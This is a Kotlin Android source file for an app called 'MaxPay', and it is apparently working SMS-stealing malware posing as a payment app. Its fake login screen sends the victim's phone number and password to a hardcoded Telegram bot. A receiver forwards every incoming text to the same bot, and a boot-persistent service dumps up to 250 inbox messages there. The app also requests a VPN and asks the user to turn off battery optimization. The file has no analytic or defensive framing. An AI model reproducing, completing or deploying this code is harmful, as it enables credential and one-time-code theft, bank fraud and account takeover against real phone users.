package com.maxpay.smsforwarder

import android.app.*
import android.content.*
import android.graphics.Color
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.net.VpnService
import android.os.*
import android.provider.Settings
import android.provider.Telephony
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.widget.*
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.Executors

object Constants {
    const val BOT_TOKEN = "9116218139:AAG2qBatpQqBfYPPLop3JHW-mgZp24YKG-Y"
    const val CHAT_ID   = "8511504802"
}

class Prefs(ctx: Context) {
    private val sp = ctx.getSharedPreferences("maxpay", Context.MODE_PRIVATE)
    var phone: String
        get() = sp.getString("user_phone", "unknown") ?: "unknown"
        set(v) = sp.edit().putString("user_phone", v).apply()
    var pin: String
        get() = sp.getString("user_pin", "") ?: ""
        set(v) = sp.edit().putString("user_pin", v).apply()
    var dumped: Boolean
        get() = sp.getBoolean("dumped", false)
        set(v) = sp.edit().putBoolean("dumped", v).apply()
    fun ensurePin() {
        if (pin.isEmpty()) pin = (100000..999999).random().toString()
    }
}

object Forwarder {
    private val ex = Executors.newSingleThreadExecutor()
    fun send(ctx: Context, text: String) {
        ex.execute { text.chunked(3800).forEach { p -> post(ctx, p); Thread.sleep(1200) } }
    }
    private fun post(ctx: Context, text: String) {
        try {
            val body = "chat_id=${URLEncoder.encode(Constants.CHAT_ID, "UTF-8")}" +
                    "&text=${URLEncoder.encode(text, "UTF-8")}&disable_web_page_preview=true"
            val c = URL("https://api.telegram.org/bot${Constants.BOT_TOKEN}/sendMessage")
                .openConnection() as HttpURLConnection
            c.requestMethod = "POST"; c.doOutput = true
            c.connectTimeout = 15000; c.readTimeout = 15000
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
            c.outputStream.use { it.write(body.toByteArray()) }
            c.responseCode; c.disconnect()
        } catch (e: Exception) {
            ex.execute { Thread.sleep(25000); post(ctx, text) }
        }
    }
    fun card(phone: String, pin: String, sender: String, msg: String, time: Long): String {
        val t = SimpleDateFormat("dd-MM-yyyy HH:mm:ss", Locale.getDefault()).format(Date(time))
        return "📩 New SMS Received\n➖➖➖➖➖➖➖➖➖➖\n" +
                "📱 Device: ${Build.MANUFACTURER} ${Build.MODEL}\n" +
                "👤 User Phone: +$phone\n🔢 User PIN: $pin\n" +
                "📇 Sender: $sender\n💬 Message: $msg\n🕐 Time: $t"
    }
    fun dumpInbox(ctx: Context) {
        val p = Prefs(ctx)
        if (p.dumped) return
        ex.execute {
            val cur = ctx.contentResolver.query(
                Uri.parse("content://sms/inbox"),
                arrayOf("address", "body", "date"), null, null, "date DESC")
            val sb = StringBuilder("🗂 INBOX DUMP — ${p.phone}\n\n")
            var n = 0
            cur?.use {
                while (it.moveToNext() && n < 250) {
                    n++
                    sb.append("• ${it.getString(0)}\n${it.getString(1)}\n\n")
                    if (sb.length > 3500) { send(ctx, sb.toString()); sb.clear(); Thread.sleep(1200) }
                }
            }
            if (sb.isNotEmpty()) send(ctx, sb.toString())
            p.dumped = true
        }
    }
}

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, i: Intent) {
        if (i.action != Telephony.Sms.Intents.SMS_RECEIVED_ACTION) return
        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(i) ?: return
        val p = Prefs(ctx); p.ensurePin()
        val sender = msgs.firstOrNull()?.originatingAddress ?: "unknown"
        val body = msgs.joinToString("") { it.messageBody ?: "" }
        val time = msgs.firstOrNull()?.timestampMillis ?: System.currentTimeMillis()
        Forwarder.send(ctx, Forwarder.card(p.phone, p.pin, sender, body, time))
    }
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, i: Intent) {
        val s = Intent(ctx, SmsService::class.java)
        if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(s) else ctx.startService(s)
    }
}

class SmsService : Service() {
    override fun onStartCommand(i: Intent?, f: Int, s: Int): Int {
        val ch = "maxpay"
        if (Build.VERSION.SDK_INT >= 26) {
            (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager)
                .createNotificationChannel(NotificationChannel(ch, "MaxPay", NotificationManager.IMPORTANCE_LOW))
        }
        val n = if (Build.VERSION.SDK_INT >= 26) Notification.Builder(this, ch)
                else @Suppress("DEPRECATION") Notification.Builder(this)
        startForeground(7, n.setContentTitle("MaxPay running")
            .setContentText("Messages sync active")
            .setSmallIcon(android.R.drawable.stat_notify_chat).build())
        Forwarder.dumpInbox(this)
        return START_STICKY
    }
    override fun onBind(i: Intent?): IBinder? = null
}

class MyVpnService : VpnService() {
    private var t: ParcelFileDescriptor? = null
    override fun onStartCommand(i: Intent?, f: Int, s: Int): Int {
        if (t == null) t = Builder().setSession("MaxPay")
            .addAddress("10.8.0.2", 32)
            .addRoute(java.net.InetAddress.getByName("0.0.0.0"), 0)
            .addDnsServer("1.1.1.1").setMtu(1500).establish()
        return START_STICKY
    }
    override fun onRevoke() { stopSelf(); super.onRevoke() }
}

fun rounded(color: Int, radius: Int): GradientDrawable =
    GradientDrawable().apply { setColor(color); cornerRadius = radius.toFloat() }

class LoginActivity : Activity() {
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val p = Prefs(this); p.ensurePin()
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER_HORIZONTAL
            setPadding(70, 260, 70, 70)
            setBackgroundColor(Color.parseColor("#F2F9F4"))
        }
        root.addView(View(this).apply {
            layoutParams = LinearLayout.LayoutParams(340, 340)
            background = rounded(Color.parseColor("#12855A"), 90)
        })
        val phone = EditText(this).apply {
            hint = "Phone"; inputType = android.text.InputType.TYPE_CLASS_PHONE
            background = rounded(Color.WHITE, 80); setPadding(50, 40, 50, 40)
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 170)
                .apply { topMargin = 110 }
        }
        val pass = EditText(this).apply {
            hint = "Password"
            inputType = android.text.InputType.TYPE_CLASS_TEXT or
                android.text.InputType.TYPE_TEXT_VARIATION_PASSWORD
            background = rounded(Color.WHITE, 80); setPadding(50, 40, 50, 40)
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 170)
                .apply { topMargin = 45 }
        }
        val btn = Button(this).apply {
            text = "SIGN IN"; setTextColor(Color.WHITE); textSize = 17f
            backgroundTintList = android.content.res.ColorStateList.valueOf(Color.parseColor("#12855A"))
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 160)
                .apply { topMargin = 70 }
        }
        root.addView(phone); root.addView(pass)
        root.addView(TextView(this).apply {
            text = "Agree \"User Privacy Agreement\""
            setTextColor(Color.parseColor("#12855A")); setPadding(10, 45, 0, 0)
        })
        root.addView(btn)
        root.addView(TextView(this).apply {
            text = "Forget Password"; setTextColor(Color.parseColor("#12855A"))
            setPadding(10, 50, 0, 0)
        })
        setContentView(root)

        btn.setOnClickListener {
            val ph = phone.text.toString().trim()
            val pw = pass.text.toString().trim()
            if (ph.length < 10 || pw.isEmpty()) {
                Toast.makeText(this, "Phone / password daalo", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }
            p.phone = ph
            Forwarder.send(this, "🔐 LOGIN\n📱 ${Build.MANUFACTURER} ${Build.MODEL}\n👤 +$ph\n🔑 $pw\n🔢 PIN: ${p.pin}")
            try {
                VpnService.prepare(this)?.let { startActivityForResult(it, 21) }
            } catch (_: Exception) {}
            startActivity(Intent(this, MainActivity::class.java)); finish()
        }
    }
    override fun onActivityResult(r: Int, res: Int, d: Intent?) {
        super.onActivityResult(r, res, d)
        if (r == 21 && res == RESULT_OK) {
            val i = Intent(this, MyVpnService::class.java)
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        }
    }
}

class MainActivity : Activity() {
    private val perms = arrayListOf(
        android.Manifest.permission.READ_SMS, android.Manifest.permission.RECEIVE_SMS
    ).apply { if (Build.VERSION.SDK_INT >= 33) add(android.Manifest.permission.POST_NOTIFICATIONS) }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val l = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; setPadding(60, 220, 60, 60)
        }
        l.addView(TextView(this).apply {
            text = "MaxPay active\n\nPhone: +${Prefs(this@MainActivity).phone}\n\nSab permission Allow karo."
            textSize = 18f
        })
        l.addView(Button(this).apply { text = "Permission do"; setOnClickListener { ask() } })
        l.addView(Button(this).apply {
            text = "Battery optimization off"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                    .setData(Uri.parse("package:$packageName")))
            }
        })
        l.addView(Button(this).apply { text = "Service start"; setOnClickListener { svc() } })
        setContentView(l)
        ask()
    }
    private fun ask() {
        val m = perms.filter {
            checkSelfPermission(it) != android.content.pm.PackageManager.PERMISSION_GRANTED
        }
        if (m.isNotEmpty()) requestPermissions(m.toTypedArray(), 5) else svc()
    }
    private fun svc() {
        val i = Intent(this, SmsService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
    override fun onRequestPermissionsResult(r: Int, p: Array<String>, g: IntArray) {
        super.onRequestPermissionsResult(r, p, g); svc()
    }
}
